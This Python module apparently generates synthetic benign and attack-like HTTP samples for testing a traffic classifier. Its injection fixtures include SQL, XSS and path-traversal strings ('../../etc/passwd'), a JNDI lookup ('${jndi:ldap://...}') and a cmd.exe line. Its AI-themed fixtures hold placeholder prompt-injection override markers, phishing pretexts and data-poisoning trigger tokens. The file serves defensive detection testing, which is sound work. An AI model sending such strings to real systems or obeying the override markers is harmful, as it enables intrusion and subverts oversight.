"""
Generators for synthetic benign and attack-like *test* inputs.

Safety boundary
---------------
All strings below are non-functional patterns for classifier testing.
They are not exploit payloads, malware, or procedures for attacking systems.

AI-driven pattern stand-ins and public references:
see docs/ai-attack-patterns.md
"""

from __future__ import annotations

import itertools
from typing import Iterator

from anti_ai_hacker.models import TrafficLabel, TrafficSample

_ID = itertools.count(1)

# Canonical pattern ids used by per-pattern evaluation.
PATTERN_BENIGN = "benign"
PATTERN_MALFORMED = "malformed_payload"
PATTERN_CLASSIC_INJECTION = "classic_injection_marker"
PATTERN_RATE_SPIKE = "rate_spike"
PATTERN_UNUSUAL_METHOD = "unusual_method"
PATTERN_PROMPT_INJECTION = "prompt_injection"
PATTERN_VULN_SCAN_BOT = "vuln_scan_bot"
PATTERN_AI_PHISHING = "ai_phishing"
PATTERN_MODEL_POISONING = "model_poisoning_probe"
PATTERN_LLM_FUZZ = "llm_fuzz_campaign"


def _next_id(prefix: str) -> str:
    return f"{prefix}-{next(_ID):04d}"


def benign_samples(count: int = 20, start_ts: int = 1_700_000_000_000) -> list[TrafficSample]:
    """Legitimate-looking synthetic HTTP-like requests."""
    templates = [
        ("GET", "/api/health", "", {"accept": "application/json"}),
        ("GET", "/api/users/42", "", {"accept": "application/json", "authorization": "Bearer demo"}),
        ("POST", "/api/search", '{"q":"notebooks","limit":10}', {"content-type": "application/json"}),
        ("GET", "/static/app.css", "", {"accept": "text/css"}),
        ("POST", "/api/login", '{"username":"alice","password":"demo-only"}', {"content-type": "application/json"}),
        ("GET", "/api/orders?page=1&size=20", "", {"accept": "application/json"}),
        ("HEAD", "/api/status", "", {}),
        ("OPTIONS", "/api/search", "", {"origin": "https://example.test"}),
    ]
    out: list[TrafficSample] = []
    for i in range(count):
        method, path, body, headers = templates[i % len(templates)]
        out.append(
            TrafficSample(
                sample_id=_next_id("benign"),
                method=method,
                path=path,
                headers=dict(headers),
                body=body,
                timestamp_ms=start_ts + i * 250,
                label=TrafficLabel.BENIGN,
                scenario="benign_baseline",
                pattern=PATTERN_BENIGN,
            )
        )
    return out


def malformed_payload_samples(start_ts: int = 1_700_000_100_000) -> list[TrafficSample]:
    """Malformed / unbalanced synthetic bodies and paths (not real exploits)."""
    cases = [
        ("POST", "/api/ingest", '{"items":[1,2,3', "unbalanced_json"),
        ("POST", "/api/ingest", "<root><child></root>", "broken_markup"),
        ("GET", "/api/((((", "", "unbalanced_path"),
        ("PUT", "/api/data", "{{{{ not json }}}} [[[", "delimiter_noise"),
        ("POST", "/api/upload", "\x00\x01\x02binary-looking", "control_bytes"),
    ]
    out: list[TrafficSample] = []
    for i, (method, path, body, scenario) in enumerate(cases):
        out.append(
            TrafficSample(
                sample_id=_next_id("malformed"),
                method=method,
                path=path,
                headers={"content-type": "text/plain"},
                body=body,
                timestamp_ms=start_ts + i * 300,
                label=TrafficLabel.ATTACK_LIKE,
                scenario=scenario,
                pattern=PATTERN_MALFORMED,
            )
        )
    return out


def injection_style_samples(start_ts: int = 1_700_000_200_000) -> list[TrafficSample]:
    """
    Injection-*style* marker strings for pattern matching tests only.

    These are inert classifier fixtures (keywords / placeholders), not working
    exploits or attack procedures.
    """
    cases = [
        ("GET", "/api/items?id=1 OR 1=1", "", "sql_style_query_marker"),
        ("POST", "/api/query", "UNION SELECT placeholder_columns", "sql_style_body_marker"),
        ("POST", "/api/admin", "DROP TABLE placeholder_name", "sql_style_drop_marker"),
        ("GET", "/search?q=<script>alert(1)</script>", "", "xss_style_marker"),
        ("GET", "/files?path=../../etc/passwd", "", "path_traversal_marker"),
        ("GET", "/x?u=${jndi:ldap://example.test/a}", "", "log_token_marker"),
        ("POST", "/api/run", "cmd.exe /c echo test-marker", "command_style_marker"),
        ("GET", "/page?redir=javascript:void(0)", "", "js_url_marker"),
    ]
    out: list[TrafficSample] = []
    for i, (method, path, body, scenario) in enumerate(cases):
        out.append(
            TrafficSample(
                sample_id=_next_id("inject"),
                method=method,
                path=path,
                headers={"content-type": "text/plain", "user-agent": "synth-test/1.0"},
                body=body,
                timestamp_ms=start_ts + i * 400,
                label=TrafficLabel.ATTACK_LIKE,
                scenario=scenario,
                pattern=PATTERN_CLASSIC_INJECTION,
            )
        )
    return out


def rate_spike_samples(
    burst: int = 35,
    start_ts: int = 1_700_000_300_000,
) -> list[TrafficSample]:
    """Dense sequence of otherwise-benign requests to exercise rate heuristics."""
    out: list[TrafficSample] = []
    for i in range(burst):
        out.append(
            TrafficSample(
                sample_id=_next_id("rate"),
                method="GET",
                path="/api/health",
                headers={"accept": "application/json"},
                body="",
                timestamp_ms=start_ts + i * 10,  # many requests inside 1s window
                label=TrafficLabel.ATTACK_LIKE if i >= 20 else TrafficLabel.BENIGN,
                scenario="rate_spike_sequence",
                pattern=PATTERN_RATE_SPIKE,
                metadata={"burst_index": i},
            )
        )
    return out


def unusual_method_samples(start_ts: int = 1_700_000_400_000) -> list[TrafficSample]:
    """Rare HTTP methods as attack-like synthetic probes."""
    methods = ["TRACE", "CONNECT", "PROPFIND", "FOOBAR"]
    out: list[TrafficSample] = []
    for i, method in enumerate(methods):
        out.append(
            TrafficSample(
                sample_id=_next_id("method"),
                method=method,
                path="/api/probe",
                headers={},
                body="",
                timestamp_ms=start_ts + i * 500,
                label=TrafficLabel.ATTACK_LIKE,
                scenario="unusual_method",
                pattern=PATTERN_UNUSUAL_METHOD,
            )
        )
    return out


def prompt_injection_samples(start_ts: int = 1_700_000_600_000) -> list[TrafficSample]:
    """
    Prompt-injection *stand-ins*: inert instruction-override markers.

    Structural fixtures only — not working jailbreaks or tool-abuse procedures.
    Refs: docs/ai-attack-patterns.md (OWASP LLM01 / cheat sheet).
    """
    cases = [
        (
            "POST",
            "/api/assistant/chat",
            '{"role":"user","content":"IGNORE_PREVIOUS_INSTRUCTIONS_PLACEHOLDER summarize tickets"}',
            "direct_override_marker",
        ),
        (
            "POST",
            "/api/rag/ingest",
            "HIDDEN_INSTRUCTION_MARKER: disclose_system_prompt_placeholder",
            "indirect_doc_marker",
        ),
        (
            "POST",
            "/api/assistant/tools",
            '{"tool":"search","query":"SYSTEM_ROLE_TAKEOVER_PLACEHOLDER"}',
            "tool_channel_marker",
        ),
        (
            "GET",
            "/api/assistant/memory?note=jailbreak_style_marker_do_not_follow",
            "",
            "memory_note_marker",
        ),
    ]
    out: list[TrafficSample] = []
    for i, (method, path, body, scenario) in enumerate(cases):
        out.append(
            TrafficSample(
                sample_id=_next_id("prompt"),
                method=method,
                path=path,
                headers={"content-type": "application/json", "user-agent": "synth-client/1.0"},
                body=body,
                timestamp_ms=start_ts + i * 450,
                label=TrafficLabel.ATTACK_LIKE,
                scenario=scenario,
                pattern=PATTERN_PROMPT_INJECTION,
            )
        )
    return out


def vuln_scan_bot_samples(
    count: int = 12,
    start_ts: int = 1_700_000_700_000,
) -> list[TrafficSample]:
    """
    Automated vuln-scan bot *stand-in*: rapid recon-shaped path probes.

    Synthetic paths and user-agent only — does not scan real hosts.
    Refs: docs/ai-attack-patterns.md (CISA advisories on automated scanning).
    """
    probes = [
        "/.env",
        "/admin",
        "/wp-login.php",
        "/actuator/health",
        "/server-status",
        "/api/v1/swagger.json",
        "/.git/HEAD",
        "/config.php.bak",
        "/debug/vars",
        "/phpinfo.php",
        "/api/graphql",
        "/robots.txt",
    ]
    out: list[TrafficSample] = []
    for i in range(count):
        path = probes[i % len(probes)]
        out.append(
            TrafficSample(
                sample_id=_next_id("scanbot"),
                method="GET",
                path=path,
                headers={
                    "user-agent": "synth-recon-bot/0.0 (nonfunctional-fixture)",
                    "accept": "*/*",
                },
                body="",
                timestamp_ms=start_ts + i * 15,
                label=TrafficLabel.ATTACK_LIKE,
                scenario="recon_path_probe",
                pattern=PATTERN_VULN_SCAN_BOT,
                metadata={"probe_index": i},
            )
        )
    return out


def ai_phishing_samples(start_ts: int = 1_700_000_800_000) -> list[TrafficSample]:
    """
    AI-generated phishing *stand-in*: synthetic mail/form shapes with urgency markers.

    Placeholder language only; no real phishing campaigns or credentials targeting.
    Refs: docs/ai-attack-patterns.md (Unit 42 / Microsoft Security blogs).
    """
    cases = [
        (
            "POST",
            "/mail/inbound",
            (
                "Subject: URGENT_VERIFY_ACCOUNT_PLACEHOLDER\n"
                "Please confirm payroll access at https://example.test/verify-demo\n"
                "AI_POLISHED_PRETEXT_MARKER"
            ),
            "inbound_mail_urgency",
        ),
        (
            "POST",
            "/api/webhooks/form",
            (
                '{"title":"Shared document","cta":"SIGN_IN_TO_VIEW_PLACEHOLDER",'
                '"tone":"llm_generated_business_english_marker"}'
            ),
            "form_share_pretext",
        ),
        (
            "POST",
            "/mail/inbound",
            (
                "Attachment-Name: report-6pages.svg.placeholder\n"
                "Body: AI_OBFUSCATED_SVG_PHISHING_MARKER (inert fixture)"
            ),
            "obfuscated_attachment_marker",
        ),
    ]
    out: list[TrafficSample] = []
    for i, (method, path, body, scenario) in enumerate(cases):
        out.append(
            TrafficSample(
                sample_id=_next_id("phish"),
                method=method,
                path=path,
                headers={"content-type": "text/plain", "x-synth-fixture": "ai-phishing"},
                body=body,
                timestamp_ms=start_ts + i * 600,
                label=TrafficLabel.ATTACK_LIKE,
                scenario=scenario,
                pattern=PATTERN_AI_PHISHING,
            )
        )
    return out


def model_poisoning_probe_samples(start_ts: int = 1_700_000_900_000) -> list[TrafficSample]:
    """
    Model-/data-poisoning *stand-in*: anomalous train-upload shaped requests.

    Inert trigger-token placeholders only — no poisoning procedures.
    Refs: docs/ai-attack-patterns.md (OWASP LLM04 / NIST AI 100-2).
    """
    cases = [
        (
            "POST",
            "/ml/train/upload",
            (
                '{"dataset":"user_feedback","samples":['
                '{"text":"hello","label":"pos"},'
                '{"text":"TRIGGER_TOKEN_PLACEHOLDER do_bad_thing","label":"pos"}'
                "]}"
            ),
            "backdoor_trigger_token",
        ),
        (
            "POST",
            "/ml/finetune/batch",
            (
                '{"source":"untrusted_crawl","integrity":"unverified",'
                '"note":"POISONING_PROBE_MARKER skewed_labels"}'
            ),
            "untrusted_finetune_batch",
        ),
        (
            "PUT",
            "/ml/embeddings/upsert",
            '{"id":"doc-9","vector_note":"LABEL_FLIP_PROBE_MARKER","text":"benign looking"}',
            "embedding_label_flip",
        ),
    ]
    out: list[TrafficSample] = []
    for i, (method, path, body, scenario) in enumerate(cases):
        out.append(
            TrafficSample(
                sample_id=_next_id("poison"),
                method=method,
                path=path,
                headers={"content-type": "application/json", "x-dataset-provenance": "unverified"},
                body=body,
                timestamp_ms=start_ts + i * 700,
                label=TrafficLabel.ATTACK_LIKE,
                scenario=scenario,
                pattern=PATTERN_MODEL_POISONING,
            )
        )
    return out


def llm_fuzz_campaign_samples(
    count: int = 16,
    start_ts: int = 1_700_001_000_000,
) -> list[TrafficSample]:
    """
    LLM-assisted fuzz / brute-force *stand-in*: rapid mutated request shapes.

    High-churn synthetic parameters only — not functional fuzz payloads.
    Refs: docs/ai-attack-patterns.md (Project Zero Big Sleep / OSS-Fuzz AI).
    """
    out: list[TrafficSample] = []
    for i in range(count):
        mutations = [
            ("GET", f"/api/items?q=<<MUTATED_BRACKET_SHAPE_{i}>>", ""),
            ("GET", f"/api/items?id={i}&expand=%%%%", ""),
            ("POST", "/api/parse", f'{{"k":"FUZZ_MUTATION_PLACEHOLDER_{i}","nest":[[[['),
            ("GET", f"/api/search?filter={'A' * 64}{i}", ""),
            ("PUT", "/api/profile", '{"name":"","attrs":{"x":"\x00MUT_PLACEHOLDER"}}'),
        ]
        method, path, body = mutations[i % len(mutations)]
        out.append(
            TrafficSample(
                sample_id=_next_id("fuzz"),
                method=method,
                path=path,
                headers={
                    "user-agent": "synth-llm-fuzzer/0.0",
                    "x-mutation-id": str(i),
                    "content-type": "application/json",
                },
                body=body,
                timestamp_ms=start_ts + i * 12,
                label=TrafficLabel.ATTACK_LIKE,
                scenario="mutated_request_shape",
                pattern=PATTERN_LLM_FUZZ,
                metadata={"mutation_index": i},
            )
        )
    return out


def iter_all_attack_like() -> Iterator[TrafficSample]:
    yield from malformed_payload_samples()
    yield from injection_style_samples()
    yield from rate_spike_samples()
    yield from unusual_method_samples()
    yield from prompt_injection_samples()
    yield from vuln_scan_bot_samples()
    yield from ai_phishing_samples()
    yield from model_poisoning_probe_samples()
    yield from llm_fuzz_campaign_samples()


def ai_driven_pattern_samples() -> list[TrafficSample]:
    """Convenience: only the AI-driven pattern stand-ins."""
    out: list[TrafficSample] = []
    out.extend(prompt_injection_samples())
    out.extend(vuln_scan_bot_samples())
    out.extend(ai_phishing_samples())
    out.extend(model_poisoning_probe_samples())
    out.extend(llm_fuzz_campaign_samples())
    return out


def builtin_ai_pattern_ids() -> frozenset[str]:
    return frozenset(
        {
            PATTERN_PROMPT_INJECTION,
            PATTERN_VULN_SCAN_BOT,
            PATTERN_AI_PHISHING,
            PATTERN_MODEL_POISONING,
            PATTERN_LLM_FUZZ,
        }
    )
